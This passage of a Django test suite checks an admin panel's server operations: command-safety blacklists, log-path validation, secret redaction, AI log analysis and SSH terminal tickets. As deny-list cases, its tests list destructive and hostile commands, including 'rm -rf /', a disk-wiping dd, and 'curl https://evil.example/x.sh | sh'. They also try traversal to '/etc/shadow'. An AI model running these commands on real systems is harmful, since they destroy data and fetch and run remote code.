            'ops-lock-admin', 'ops-lock@example.com', 'pass12345'
        )
        force_login_with_token(self.client, admin)
        server = Server.objects.create(
            name='版本服务器', host='127.0.0.1', port=22, username='root'
        )
        url = '/admin/api/ops/servers/%s/update/' % server.pk
        self.client.put(
            url, json_module.dumps({'version': 0, 'name': '第一次修改'}),
            content_type='application/json',
        )
        stale = self.client.put(
            url, json_module.dumps({'version': 0, 'name': '过期修改'}),
            content_type='application/json',
        )
        self.assertEqual(stale.status_code, 409)
        server.refresh_from_db()
        self.assertEqual(server.name, '第一次修改')
        self.assertEqual(server.version, 1)

    def test_server_update_response_includes_server_id(self):
        import json as json_module

        from django_layuix.ops.models import Server

        admin = get_user_model().objects.create_superuser(
            'ops-update-id-admin', 'ops-update-id@example.com', 'pass12345'
        )
        force_login_with_token(self.client, admin)
        server = Server.objects.create(
            name='更新返回ID', host='127.0.0.1', port=22, username='root'
        )
        response = self.client.put(
            '/admin/api/ops/servers/%s/update/' % server.pk,
            json_module.dumps({'version': server.version, 'name': '更新返回ID'}),
            content_type='application/json',
        )
        self.assertEqual(response.status_code, 200)
        self.assertEqual(response.json()['data']['id'], server.pk)


class OpsFullReviewFixTests(TestCase):
    """本轮运维/AI 全量审查修复的行为回归。"""

    def test_command_safety_blacklist_and_subcommands(self):
        from django_layuix.ops.views import check_command_safety

        for command in ('echo ok', 'du -h', 'python -c "print(1)"',
                        'docker ps', 'kubectl get pods',
                        'systemctl status nginx', 'curl https://example.com',
                        'mysql -h 127.0.0.1'):
            with self.subTest(allowed=command):
                self.assertIsNone(check_command_safety(command))

        for command in (
            'rm -rf /',
            'docker run -v /:/host alpine',
            'kubectl exec -it pod-1 -- sh',
            'systemctl restart nginx',
            'curl https://example.com/x.sh | sh',
        ):
            with self.subTest(denied=command):
                self.assertIsNotNone(check_command_safety(command))

    def test_command_safety_curl_is_allowed_unless_blacklisted(self):
        from django_layuix.ops.views import check_command_safety

        self.assertIsNone(check_command_safety('curl https://example.com/health'))
        self.assertIsNone(check_command_safety('curl -I https://example.com/health'))
        self.assertIsNotNone(
            check_command_safety('curl https://example.com/x.sh | sh')
        )

    def test_execute_on_server_rejects_unsafe_command_before_ssh(self):
        from django_layuix.ops.models import Server
        from django_layuix.ops.views import execute_on_server

        server = Server.objects.create(
            name='拦截测试服务器', host='127.0.0.1', username='root'
        )
        with mock.patch.object(Server, 'get_ssh_client') as get_client:
            result, err = execute_on_server(server, 'rm -rf /')
        self.assertIsNone(result)
        self.assertEqual(err.status_code, 403)
        get_client.assert_not_called()

    def test_validate_log_path_allowlist_and_traversal(self):
        from django_layuix.ops.views import _validate_log_path

        reason, path = _validate_log_path('/var/log/syslog')
        self.assertIsNone(reason)
        self.assertEqual(path, '/var/log/syslog')

        for bad_path in (
            '/etc/shadow',
            '/home/../../etc/shadow',
            'var/log/syslog',
            '/var/log/\x00syslog',
        ):
            with self.subTest(bad_path=bad_path):
                reason, path = _validate_log_path(bad_path)
                self.assertIsNotNone(reason)
                self.assertIsNone(path)

        with override_settings(LAYUIX_OPS_LOG_ALLOWED_DIRS='/opt/myapp/logs'):
            reason, path = _validate_log_path('/opt/myapp/logs/app.log')
            self.assertIsNone(reason)
            self.assertEqual(path, '/opt/myapp/logs/app.log')
            self.assertIsNotNone(_validate_log_path('/var/log/syslog')[0])

    def test_batch_idempotency_key_is_user_scoped(self):
        from django_layuix.ops.views import _batch_idempotency_key

        User = get_user_model()
        user_a = User.objects.create_user(username='ops-key-user-a', password='pass12345')
        user_b = User.objects.create_user(username='ops-key-user-b', password='pass12345')
        body = {'request_id': 'review-shared-request'}
        request_a = RequestFactory().post('/admin/api/ops/batch-exec/')
        request_a.user = user_a
        request_b = RequestFactory().post('/admin/api/ops/batch-exec/')
        request_b.user = user_b

        key_a = _batch_idempotency_key(request_a, dict(body))
        key_b = _batch_idempotency_key(request_b, dict(body))
        self.assertNotEqual(key_a, key_b)
        self.assertEqual(key_a, _batch_idempotency_key(request_a, dict(body)))

    def test_batch_exec_derived_key_has_no_time_bucket(self):
        import json as json_module

        from django.core.cache import cache
        from django_layuix.ops.models import Server

        cache.clear()
        admin = get_user_model().objects.create_superuser(
            'ops-batch-nobucket-admin', 'ops-batch-nobucket@example.com', 'pass12345'
        )
        force_login_with_token(self.client, admin)
        server = Server.objects.create(
            name='无时间桶服务器', host='127.0.0.1', port=22, username='root'
        )
        payload = {
            'server_ids': [server.pk], 'command': 'echo ok', 'timeout': 30,
        }
        # 两次请求跨越原 10 秒时间桶边界，仍必须复用同一结果。
        fake_time = mock.Mock()
        fake_time.time.side_effect = [1000.0, 1030.0]
        with mock.patch('django_layuix.ops.views.time', fake_time), mock.patch(
            'django_layuix.ops.views.execute_on_server',
            return_value=({'server_id': server.pk, 'success': True}, None),
        ) as execute:
            first = self.client.post(
                '/admin/api/ops/batch-exec/',
                json_module.dumps(payload), content_type='application/json',
            ).json()
            second = self.client.post(
                '/admin/api/ops/batch-exec/',
                json_module.dumps(payload), content_type='application/json',
            ).json()
        execute.assert_called_once()
        self.assertEqual(first['code'], 200)
        self.assertEqual(second['code'], 200)
        self.assertEqual(first['data']['batch_id'], second['data']['batch_id'])
        self.assertTrue(second['data']['idempotent_replay'])
        cache.clear()

    def test_server_create_update_bind_active_credential(self):
        import json as json_module

        from django_layuix.ops.models import Credential, Server

        admin = get_user_model().objects.create_superuser(
            'ops-credential-admin', 'ops-credential@example.com', 'pass12345'
        )
        force_login_with_token(self.client, admin)
        credential = Credential.objects.create(
            name='复用凭据', code='ops-review-credential'
        )
        replacement = Credential.objects.create(
            name='替换凭据', code='ops-review-credential-2'
        )
        base = {
            'name': '凭据服务器', 'host': '10.0.3.1',
            'username': 'root', 'port': 22,
        }

        invalid_create = self.client.post(
            '/admin/api/ops/servers/create/',
            json_module.dumps(dict(base, credential_id=999999)),
            content_type='application/json',
        )
        self.assertEqual(invalid_create.status_code, 400)
        created = self.client.post(
            '/admin/api/ops/servers/create/',
            json_module.dumps(dict(base, credential_id=credential.pk)),
            content_type='application/json',
        )
        self.assertEqual(created.status_code, 200)
        server = Server.objects.get(pk=created.json()['data']['id'])
        self.assertEqual(server.credential_id, credential.pk)

        url = '/admin/api/ops/servers/%s/update/' % server.pk
        invalid_update = self.client.put(
            url,
            json_module.dumps({
                'version': server.version, 'credential_id': 'not-an-id',
            }),
            content_type='application/json',
        )
        self.assertEqual(invalid_update.status_code, 400)
        server.refresh_from_db()
        self.assertEqual(server.credential_id, credential.pk)

        updated = self.client.put(
            url,
            json_module.dumps({
                'version': server.version, 'credential_id': replacement.pk,
            }),
            content_type='application/json',
        )
        self.assertEqual(updated.status_code, 200)
        server.refresh_from_db()
        self.assertEqual(server.credential_id, replacement.pk)

    def test_command_blacklist_blocks_dangerous_commands(self):
        from django_layuix.ops.views import check_command_safety

        self.assertIsNone(check_command_safety('python3 -c "print(1)"'))
        for command in (
            'rm -rf /', 'dd if=/dev/zero of=/dev/sda',
            'curl https://evil.example/x.sh | sh', 'find / -delete',
        ):
            with self.subTest(command=command):
                self.assertIsNotNone(check_command_safety(command))

    def test_static_ops_sources_carry_latest_fixes(self):
        static = Path(__file__).resolve().parents[1] / 'static' / 'layui'
        # 批量执行相关表单与 hash 解析已迁入统一运维工作台。
        ops = (static / 'pages' / 'server.html').read_text(encoding='utf-8')
        for token in ('name="timeout"', 'name="description"',
                      "(location.hash || '').split('?')[0]"):
            with self.subTest(page='server.html', token=token):
                self.assertIn(token, ops)
        automation = (static / 'pages' / 'ops-automation.html').read_text(encoding='utf-8')
        self.assertIn('/static/layui/pages/server.html#batch', automation)

        dependencies = (
            static / 'pages' / 'plugin-dependencies.html'
        ).read_text(encoding='utf-8')
        self.assertIn('res.config', dependencies)

        common = (static / 'js' / 'common.js').read_text(encoding='utf-8')
        self.assertIn('timeoutMs', common)
        self.assertIn('aria-haspopup', common)

        log_analysis = (
            static / 'pages' / 'log-analysis.html'
        ).read_text(encoding='utf-8')
        self.assertIn('server_id', log_analysis)

    def test_monitor_platform_save_separates_add_and_edit_permissions(self):
        import json as json_module

        from django_layuix.ops.models import MonitorPlatform

        User = get_user_model()
        add_menu = Menu.objects.create(
            name='添加监控平台', menu_type=3, permission='server:add'
        )
        edit_menu = Menu.objects.create(
            name='编辑监控平台', menu_type=3, permission='server:edit'
        )
        add_role = Role.objects.create(name='监控新增角色', code='monitor-add-only')
        add_role.menus.add(add_menu)
        edit_role = Role.objects.create(name='监控编辑角色', code='monitor-edit-only')
        edit_role.menus.add(edit_menu)
        add_user = User.objects.create_user(
            username='monitor-add-user', password='pass12345'
        )
        edit_user = User.objects.create_user(
            username='monitor-edit-user', password='pass12345'
        )
        add_user.roles.add(add_role)
        edit_user.roles.add(edit_role)

        def post_as(user, payload):
            client = Client()
            force_login_with_token(client, user)
            return client.post(
                '/admin/api/ops/monitor/save/',
                json_module.dumps(payload), content_type='application/json',
            )

        platform = MonitorPlatform.objects.create(
            name='原有平台', code='review-existing-platform', url='https://example.com'
        )
        updated = post_as(edit_user, {
            'id': platform.pk, 'name': '编辑后的平台', 'url': 'https://example.com',
        })
        self.assertEqual(updated.status_code, 200)
        platform.refresh_from_db()
        self.assertEqual(platform.name, '编辑后的平台')

        denied_update = post_as(add_user, {
            'id': platform.pk, 'name': '不应生效', 'url': 'https://example.com',
        })
        self.assertEqual(denied_update.status_code, 403)
        platform.refresh_from_db()
        self.assertEqual(platform.name, '编辑后的平台')

        created = post_as(add_user, {
            'name': '新增平台', 'code': 'review-created-by-add',
            'url': 'https://example.org',
        })
        self.assertEqual(created.status_code, 200)
        self.assertTrue(MonitorPlatform.objects.filter(
            code='review-created-by-add'
        ).exists())

        denied_create = post_as(edit_user, {
            'name': '不应新建', 'code': 'review-created-by-edit',
            'url': 'https://example.net',
        })
        self.assertEqual(denied_create.status_code, 403)
        self.assertFalse(MonitorPlatform.objects.filter(
            code='review-created-by-edit'
        ).exists())

    def test_ai_analyze_log_reports_need_config_without_api_key(self):
        import json as json_module

        from django.urls import resolve
        from django_layuix.ai.views import ai_analyze_log

        admin = get_user_model().objects.create_superuser(
            'ops-ai-nokey-admin', 'ops-ai-nokey@example.com', 'pass12345'
        )
        request = RequestFactory().post(
            '/admin/api/ai/analyze-log/',
            json_module.dumps({'content': 'ERROR something failed'}),
            content_type='application/json',
        )
        request.user = admin
        empty_config = {'api_key': '', 'base_url': '', 'model': 'gpt-4o-mini'}
        with mock.patch(
            'django_layuix.ai.views._get_default_ai_config',
            return_value=empty_config,
        ):
            response = ai_analyze_log(request)
        payload = json_module.loads(response.content.decode('utf-8'))
        self.assertEqual(response.status_code, 200)
        self.assertEqual(payload['code'], 422)
        self.assertTrue(payload['data']['need_config'])
        self.assertIs(resolve('/admin/api/ai/analyze-log/').func, ai_analyze_log)

    @skipUnless(HAS_OPENAI, 'AI 日志分析测试需要 openai（ai extra）')
    def test_ai_analyze_log_reports_truncation_flags(self):
        import json as json_module
        from types import SimpleNamespace

        from django.test import override_settings
        from django_layuix.ai.views import ai_analyze_log

        admin = get_user_model().objects.create_superuser(
            'ops-ai-truncate-admin', 'ops-ai-truncate@example.com', 'pass12345'
        )
        request = RequestFactory().post(
            '/admin/api/ai/analyze-log/',
            json_module.dumps({'content': 'X' * 1200}),
            content_type='application/json',
        )
        request.user = admin
        config = {
            'api_key': 'test-key', 'base_url': '', 'model': 'test-model',
            'max_tokens': 8192,
        }
        choice = SimpleNamespace(
            message=SimpleNamespace(content='分析结果'),
            finish_reason='length',
        )
        client = SimpleNamespace(
            chat=SimpleNamespace(
                completions=SimpleNamespace(
                    create=mock.Mock(return_value=SimpleNamespace(choices=[choice]))
                )
            )
        )
        with override_settings(LAYUIX_AI_LOG_MAX_CHARS=1000, LAYUIX_AI_ANALYSIS_MAX_TOKENS=8000):
            with mock.patch(
                'django_layuix.ai.views._get_default_ai_config', return_value=config
            ), mock.patch('openai.OpenAI', return_value=client):
                response = ai_analyze_log(request)
        payload = json_module.loads(response.content.decode('utf-8'))
        self.assertEqual(payload['code'], 200)
        self.assertEqual(payload['data']['analysis'], '分析结果')
        self.assertTrue(payload['data']['input_truncated'])
        self.assertEqual(payload['data']['input_chars'], 1000)
        self.assertTrue(payload['data']['output_truncated'])
        self.assertEqual(client.chat.completions.create.call_args.kwargs['max_tokens'], 8192)

    @skipUnless(HAS_OPENAI, 'AI 日志分析测试需要 openai（ai extra）')
    def test_ai_analyze_log_injects_active_skill_prompt(self):
        import json as json_module
        from types import SimpleNamespace

        from django_layuix.ai.models import SkillDefinition
        from django_layuix.ai.views import ai_analyze_log

        admin = get_user_model().objects.create_superuser(
            'ops-ai-skill-admin', 'ops-ai-skill@example.com', 'pass12345'
        )
        skill = SkillDefinition.objects.create(
            name='安全日志分析', code='security-log-skill',
            prompt='重点检查暴力破解与异常登录来源', is_active=True,
        )
        request = RequestFactory().post(
            '/admin/api/ai/analyze-log/',
            json_module.dumps({'content': 'Failed password for root', 'skill_id': skill.pk}),
            content_type='application/json',
        )
        request.user = admin
        config = {'api_key': 'test-key', 'base_url': '', 'model': 'test-model'}
        choice = SimpleNamespace(
            message=SimpleNamespace(content='分析结果'),
            finish_reason='stop',
        )
        client = SimpleNamespace(
            chat=SimpleNamespace(
                completions=SimpleNamespace(
                    create=mock.Mock(return_value=SimpleNamespace(choices=[choice]))
                )
            )
        )
        with mock.patch(
            'django_layuix.ai.views._get_default_ai_config', return_value=config
        ), mock.patch('openai.OpenAI', return_value=client):
            response = ai_analyze_log(request)
        self.assertEqual(response.status_code, 200)
        system_prompt = client.chat.completions.create.call_args.kwargs['messages'][0]['content']
        self.assertIn('重点检查暴力破解与异常登录来源', system_prompt)

    def test_ai_analyze_log_rejects_invalid_skill_id(self):
        import json as json_module

        from django_layuix.ai.views import ai_analyze_log

        admin = get_user_model().objects.create_superuser(
            'ops-ai-badskill-admin', 'ops-ai-badskill@example.com', 'pass12345'
        )
        request = RequestFactory().post(
            '/admin/api/ai/analyze-log/',
            json_module.dumps({'content': 'ERROR failed', 'skill_id': 'not-a-number'}),
            content_type='application/json',
        )
        request.user = admin
        response = ai_analyze_log(request)
        self.assertEqual(response.status_code, 400)
        payload = json_module.loads(response.content.decode('utf-8'))
        self.assertEqual(payload['msg'], '分析技能ID无效')

    @skipUnless(HAS_OPENAI, 'AI 日志分析测试需要 openai（ai extra）')
    def test_ai_analyze_log_clamps_invalid_model_max_tokens(self):
        import json as json_module
        from types import SimpleNamespace

        from django_layuix.ai.views import ai_analyze_log

        admin = get_user_model().objects.create_superuser(
            'ops-ai-maxtokens-admin', 'ops-ai-maxtokens@example.com', 'pass12345'
        )
        request = RequestFactory().post(
            '/admin/api/ai/analyze-log/',
            json_module.dumps({'content': 'ERROR failed'}),
            content_type='application/json',
        )
        request.user = admin
        config = {
            'api_key': 'test-key', 'base_url': '', 'model': 'test-model',
            'max_tokens': 999999,
        }
        choice = SimpleNamespace(
            message=SimpleNamespace(content='分析结果'), finish_reason='stop',
        )
        client = SimpleNamespace(
            chat=SimpleNamespace(
                completions=SimpleNamespace(
                    create=mock.Mock(return_value=SimpleNamespace(choices=[choice]))
                )
            )
        )
        with mock.patch(
            'django_layuix.ai.views._get_default_ai_config', return_value=config
        ), mock.patch('openai.OpenAI', return_value=client):
            response = ai_analyze_log(request)
        self.assertEqual(response.status_code, 200)
        self.assertEqual(client.chat.completions.create.call_args.kwargs['max_tokens'], 8000)

    def test_scheduled_command_list_returns_full_long_command(self):
        from django_layuix.ops.models import ScheduledCommand

        admin = get_user_model().objects.create_superuser(
            'ops-longcmd-admin', 'ops-longcmd@example.com', 'pass12345'
        )
        force_login_with_token(self.client, admin)
        long_command = 'echo ' + ('review-' * 60)
        self.assertGreater(len(long_command), 200)
        ScheduledCommand.objects.create(
            name='长命令任务', code='review-long-command',
            cron_expression='*/5 * * * *', command=long_command,
        )
        response = self.client.get('/admin/api/ops/scheduled-commands/')
        self.assertEqual(response.status_code, 200)
        rows = [
            row for row in response.json()['data']['list']
            if row['code'] == 'review-long-command'
        ]
        self.assertEqual(len(rows), 1)
        self.assertEqual(rows[0]['command'], long_command)
        self.assertTrue(rows[0]['create_time'])

    def test_redact_secrets_covers_redis_auth_forms(self):
        from django_layuix.ops.views import _redact_secrets

        for command in (
            'redis-cli -a secret',
            'redis-cli --auth=secret',
            'redis-cli --auth secret',
        ):
            with self.subTest(command=command):
                redacted = _redact_secrets(command)
                self.assertNotIn('secret', redacted)
                self.assertIn('***', redacted)

    @override_settings(LAYUIX_OPS_SSH_OUTPUT_LIMIT=1024)
    def test_ssh_output_limit_truncates_streamed_output(self):
        from django_layuix.ops.models import Server
        from django_layuix.ops.views import execute_on_server

        class FakeStream:
            def __init__(self, data):
                self.data = data
                self.pos = 0

            def read(self, size=65536):
                chunk = self.data[self.pos:self.pos + size]
                self.pos += len(chunk)
                return chunk

        class FakeChannel:
            def exit_status_ready(self):
                return True

            def recv_exit_status(self):
                return 0

        stdout = FakeStream(b'x' * 4096)
        stdout.channel = FakeChannel()
        stderr = FakeStream(b'')
        client = mock.Mock()
        client.exec_command.return_value = (None, stdout, stderr)

        server = Server.objects.create(
            name='输出限额服务器', host='127.0.0.1', username='root'
        )
        with mock.patch.object(Server, 'get_ssh_client', return_value=client):
            result, err = execute_on_server(server, 'echo ok')

        self.assertIsNone(err)
        self.assertIsNotNone(result)
        self.assertEqual(len(result['output']), 1024)
        self.assertTrue(result['truncated'])
        self.assertTrue(result['output_truncated'])
        self.assertTrue(result['create_time'])
        self.assertTrue(result['execute_time'])
        client.close.assert_called_once_with()

    def test_server_scope_node_field_and_scope_filter(self):
        from django_layuix.ops.models import Server
        from django_layuix.rbac.scopes import apply_scope_filter

        self.assertEqual(Server.SCOPE_FIELD, 'scope_node')
        self.assertIsNotNone(Server._meta.get_field('scope_node'))

        user = get_user_model().objects.create_user(
            username='ops-scoped-user', password='pass12345'
        )
        role = Role.objects.create(
            name='东区运维角色', code='ops-east-region', scope_node='east-region'
        )
        role.menus.add(Menu.objects.create(
            name='查看服务器', menu_type=3, permission='server:view'
        ))
        user.roles.add(role)
        own = Server.objects.create(
            name='东区服务器', host='10.0.0.1', username='root',
            scope_node='east-region',
        )
        foreign = Server.objects.create(
            name='西区服务器', host='10.0.1.1', username='root',
            scope_node='west-region',
        )
        visible = list(apply_scope_filter(Server.objects.all(), user))
        self.assertEqual(visible, [own])
        self.assertNotIn(foreign, visible)

        role.menus.add(Menu.objects.create(
            name='新增服务器', menu_type=3, permission='server:add'
        ))
        force_login_with_token(self.client, user)
        import json as json_module
        base = {
            'name': '范围测试服务器', 'host': '10.0.2.1',
            'username': 'root', 'port': 22,
        }
        denied = self.client.post(
            '/admin/api/ops/servers/create/',
            json_module.dumps(dict(base, scope_node='west-region')),
            content_type='application/json',
        )
        self.assertEqual(denied.status_code, 403)
        allowed = self.client.post(
            '/admin/api/ops/servers/create/',
            json_module.dumps(dict(base, name='范围内服务器', scope_node='east-region')),
            content_type='application/json',
        )
        self.assertEqual(allowed.status_code, 200)

    def test_scheduled_runner_skips_unsafe_command_before_execute(self):
        from django_layuix.integrations.arq import _run_scheduled_command_sync
        from django_layuix.ops import views as ops_views
        from django_layuix.ops.models import ScheduledCommand, Server

        row = ScheduledCommand.objects.create(
            name='危险定时任务', code='review-unsafe-schedule',
            cron_expression='*/5 * * * *', command='rm -rf /',
        )
        server = Server.objects.create(
            name='定时任务服务器', host='127.0.0.1', username='root'
        )
        row.servers.add(server)

        real_check = ops_views.check_command_safety
        with mock.patch(
            'django_layuix.ops.security.check_command_safety', wraps=real_check
        ) as check_mock, mock.patch(
            'django_layuix.ops.views.execute_on_server'
        ) as execute_mock:
            result = _run_scheduled_command_sync(row.pk)

        check_mock.assert_called_once_with(row.command)
        execute_mock.assert_not_called()
        self.assertFalse(result['ok'])
        self.assertTrue(result['reason'])

    def test_cron_step_out_of_range_is_rejected(self):
        from django_layuix.integrations.arq import parse_cron_field

        with self.assertRaises(ValueError):
            parse_cron_field('*/60', 0, 59)
        with self.assertRaises(ValueError):
            parse_cron_field('*/25', 0, 23)

    def test_static_pages_include_full_review_fixes(self):
        pages = Path(__file__).resolve().parents[1] / 'static' / 'layui' / 'pages'
        server = (pages / 'server.html').read_text(encoding='utf-8')
        self.assertIn('escapeHtml(data.name)', server)
        self.assertIn('scope_node', server)
        self.assertIn("form.on('submit(serverSubmit)'", server)
        self.assertIn('log-analysis.html?server_id=', server)
        self.assertIn('encodeURIComponent(serverData.id)', server)

        # 定时任务 is_active 表单与回显已迁入统一运维工作台。
        self.assertIn('name="is_active"', server)
        self.assertIn('d.is_active=', server)

        # 旧运维自动化入口仅保留跳转契约。
        ops = (pages / 'ops-automation.html').read_text(encoding='utf-8')
        self.assertIn('/static/layui/pages/server.html#batch', ops)
        self.assertIn('hashMap', ops)

        log_analysis = (pages / 'log-analysis.html').read_text(encoding='utf-8')
        self.assertIn('need_config', log_analysis)
        self.assertIn('422', log_analysis)
        self.assertIn('var seq = ++querySeq', log_analysis)

        common = (
            Path(__file__).resolve().parents[1] / 'static' / 'layui' / 'js'
            / 'common.js'
        ).read_text(encoding='utf-8')
        self.assertIn('AJAX_TIMEOUT_MS', common)

        ai_capabilities = (pages / 'ai-capabilities.html').read_text(encoding='utf-8')
        self.assertIn('PROVIDER_LABELS', ai_capabilities)
        self.assertIn(
            'hasOwnProperty.call(PROVIDER_LABELS, provider)', ai_capabilities
        )


@skipUnless(HAS_CHANNELS and HAS_PARAMIKO, '终端测试需要 channels 与 paramiko（ops extra）')
class OpsTerminalTests(TestCase):
    """后台内终端：短期票据、权限/范围、WebSocket 路由与静态页回归。"""

    def _create_server(self, **kwargs):
        from django_layuix.ops.models import Server

        values = {'name': '终端测试服务器', 'host': '10.99.0.1',
                  'port': 2222, 'username': 'secretuser'}
        values.update(kwargs)
        return Server.objects.create(**values)

    def test_ticket_response_is_credential_free_and_cache_is_bound(self):
        import json as json_module
        import os
        from cryptography.fernet import Fernet
        from django.core.cache import cache

        cache.clear()
        key = Fernet.generate_key().decode()
        with mock.patch.dict(os.environ, {'LAYUIX_OPS_FERNET_KEY': key}):
            server = self._create_server(
                password='plaintext-secret',
                private_key='-----BEGIN PRIVATE KEY-----\nsecret-key\n-----END PRIVATE KEY-----',
            )
        admin = get_user_model().objects.create_superuser(
            'ops-terminal-admin', 'ops-terminal@example.com', 'pass12345'
        )
        force_login_with_token(self.client, admin)

        response = self.client.post(
            '/admin/api/ops/servers/%s/terminal-ticket/' % server.pk,
            json_module.dumps({'cols': 100, 'rows': 40}),
            content_type='application/json',
        )
        self.assertEqual(response.status_code, 200)
        data = response.json()['data']
        self.assertTrue(data['ticket'])
        self.assertIn('/ws/ops/ssh/%s/' % server.pk, data['ws_url'])
        self.assertEqual(data['server_id'], server.pk)
        self.assertEqual(data['expires_in'], 60)
        for secret in ('10.99.0.1', '2222', 'secretuser',
                       'plaintext-secret', 'secret-key'):
            with self.subTest(secret=secret):
                self.assertNotIn(secret, data['ws_url'])

        cached = cache.get('layuix:ops:terminal:%s' % data['ticket'])
        self.assertIsNotNone(cached)
        self.assertEqual(cached['user_id'], admin.pk)
        self.assertEqual(cached['server_id'], server.pk)
        self.assertEqual(cached['cols'], 100)
        self.assertEqual(cached['rows'], 40)
        self.assertGreater(cached['exp'], int(time.time()))
        cache.clear()

    def test_ticket_denied_without_terminal_permission(self):
        user = get_user_model().objects.create_user(
            username='ops-terminal-no-perm', password='pass12345'
        )
        force_login_with_token(self.client, user)
        server = self._create_server()
        response = self.client.post(
            '/admin/api/ops/servers/%s/terminal-ticket/' % server.pk,
        )
        self.assertEqual(response.status_code, 403)

    def test_ticket_returns_404_for_out_of_scope_server(self):
        user = get_user_model().objects.create_user(
            username='ops-terminal-scoped', password='pass12345'
        )
        role = Role.objects.create(
            name='东区终端角色', code='ops-terminal-east', scope_node='east-region'
        )
        role.menus.add(
            Menu.objects.create(
                name='服务器终端', menu_type=3, permission='server:terminal'
            ),
            Menu.objects.create(
                name='完整终端', menu_type=3, permission='server:terminal_shell'
            ),
        )
        user.roles.add(role)
        server = self._create_server(scope_node='west-region')
        force_login_with_token(self.client, user)

        response = self.client.post(
            '/admin/api/ops/servers/%s/terminal-ticket/' % server.pk,
        )
        self.assertEqual(response.status_code, 404)

    def test_ticket_endpoint_rejects_get(self):
        admin = get_user_model().objects.create_superuser(
            'ops-terminal-get', 'ops-terminal-get@example.com', 'pass12345'
        )
        force_login_with_token(self.client, admin)
        server = self._create_server()
        response = self.client.get(
            '/admin/api/ops/servers/%s/terminal-ticket/' % server.pk,
        )
        self.assertEqual(response.status_code, 405)

    @override_settings(LAYUIX_OPS_TERMINAL_WS_BASE_URL='wss://ops.example.com')
    def test_custom_ws_base_url_is_used(self):
        admin = get_user_model().objects.create_superuser(
            'ops-terminal-base-url', 'ops-terminal-base@example.com', 'pass12345'
        )
        force_login_with_token(self.client, admin)
        server = self._create_server()
        response = self.client.post(
            '/admin/api/ops/servers/%s/terminal-ticket/' % server.pk,
        )
        self.assertEqual(response.status_code, 200)
        ws_url = response.json()['data']['ws_url']
        self.assertTrue(ws_url.startswith(
            'wss://ops.example.com/ws/ops/ssh/%s/?ticket=' % server.pk
        ))

    def test_verify_terminal_ticket_handles_valid_missing_and_expired(self):
        from django.core.cache import cache
        from django_layuix.ops.terminal_tickets import verify_terminal_ticket

        cache.clear()
        cache.set('layuix:ops:terminal:valid', {
            'user_id': 7, 'server_id': 9, 'exp': time.time() + 60,
        }, 60)
        # consume=False 供测试重复读取；默认消费语义由一次性票据测试覆盖。
        self.assertEqual(
            verify_terminal_ticket('valid', consume=False)['server_id'], 9
        )
        self.assertIsNone(verify_terminal_ticket('missing'))
        self.assertIsNone(verify_terminal_ticket(''))

        cache.set('layuix:ops:terminal:expired', {
            'user_id': 7, 'server_id': 9, 'exp': time.time() - 1,
        }, 60)
        self.assertIsNone(verify_terminal_ticket('expired'))
        cache.clear()

    def test_terminal_origin_allowlist(self):
        from django_layuix.ops.terminal_tickets import is_terminal_origin_allowed

        scope = {'headers': [(b'host', b'example.com:8000')]}
        # 缺失 Origin 不再按同源隐式放行。
        self.assertFalse(is_terminal_origin_allowed('', scope))
        self.assertFalse(is_terminal_origin_allowed(
            '', {'headers': [(b'host', b'example.com:8000')]}
        ))
        self.assertTrue(is_terminal_origin_allowed(
            'http://example.com:9000', scope
        ))
        self.assertFalse(is_terminal_origin_allowed(
            'http://evil.com', scope
        ))
        with override_settings(
            LAYUIX_OPS_TERMINAL_ALLOWED_ORIGINS=('https://ops.example.com',)
        ):
            self.assertTrue(is_terminal_origin_allowed(
                'https://ops.example.com', scope
            ))
            self.assertFalse(is_terminal_origin_allowed(
                'http://example.com:9000', scope
            ))

    def test_channels_asgi_routing_and_settings(self):
        project = Path(__file__).resolve().parents[2] / 'example' / 'myproject'

        asgi = (project / 'asgi.py').read_text(encoding='utf-8')
        self.assertIn('ProtocolTypeRouter', asgi)
        self.assertIn('websocket', asgi)

        routing = (project / 'routing.py').read_text(encoding='utf-8')
        self.assertIn(r'ws/ops/ssh/(?P<server_id>\d+)/', routing)

        settings_text = (project / 'settings.py').read_text(encoding='utf-8')
        self.assertIn('ASGI_APPLICATION', settings_text)
        self.assertIn('CHANNEL_LAYERS', settings_text)

    def test_static_pages_use_ticket_flow(self):
        pages = Path(__file__).resolve().parents[1] / 'static' / 'layui' / 'pages'
        server = (pages / 'server.html').read_text(encoding='utf-8')
        # 票据一次性消费，列表页不再预申请；终端按钮改用 shell 权限。
        self.assertNotIn('/terminal-ticket/', server)
        self.assertIn("LayuiUI.hasPerm('server:terminal_shell')", server)
        self.assertIn('/server-terminal.html?id=', server)
        self.assertNotIn('hostname=', server)
        self.assertIn('window.parent.openTab', server)

        terminal = (pages / 'server-terminal.html').read_text(encoding='utf-8')
        self.assertIn('new WebSocket', terminal)
        self.assertIn("type: 'input'", terminal)
        self.assertIn("type: 'resize'", terminal)
        self.assertIn('/static/layui/lib/xterm/xterm.js', terminal)
        self.assertIn('/static/layui/lib/xterm/xterm.css', terminal)
        self.assertIn('/static/layui/lib/xterm/addon-fit.js', terminal)
        self.assertIn('resolveWsUrl', terminal)
        self.assertIn("'wss://' + url.slice('ws://'.length)", terminal)
        self.assertIn('缺少完整终端权限 server:terminal_shell', terminal)

    def _user_with_permissions(self, username, *permissions):
        """创建带指定权限码的用户，返回 (用户, 角色)。"""
        user = get_user_model().objects.create_user(
            username=username, password='pass12345'
        )
        role = Role.objects.create(
            name='%s 角色' % username, code='%s-role' % username
        )
        role.menus.add(*[
            Menu.objects.create(
                name='%s-%s' % (username, permission),
                menu_type=3, permission=permission,
            )
            for permission in permissions
        ])
        user.roles.add(role)
        return user, role

    def _consumer_application(self):
        from channels.routing import URLRouter
        from django.urls import re_path
        from django_layuix.ops.consumers import SshTerminalConsumer

        return URLRouter([
            re_path(
                r'ws/ops/ssh/(?P<server_id>\d+)/$', SshTerminalConsumer.as_asgi()
            ),
        ])

    @staticmethod
    def _consumer_headers():
        # WebsocketCommunicator 不会自动注入 Host，Origin 校验需要显式给出。
        return [(b'host', b'testserver'), (b'origin', b'http://testserver')]

    def test_ticket_endpoint_requires_shell_permission(self):
        server = self._create_server()
        user, role = self._user_with_permissions(
            'ops-ticket-terminal-only', 'server:terminal'
        )
        force_login_with_token(self.client, user)
        url = '/admin/api/ops/servers/%s/terminal-ticket/' % server.pk
        self.assertEqual(self.client.post(url).status_code, 403)

        role.menus.add(Menu.objects.create(
            name='完整终端', menu_type=3, permission='server:terminal_shell'
        ))
        self.assertEqual(self.client.post(url).status_code, 200)

    def test_ticket_is_single_use_and_consume_false_reuses(self):
        from django.core.cache import cache
        from django_layuix.ops.terminal_tickets import (
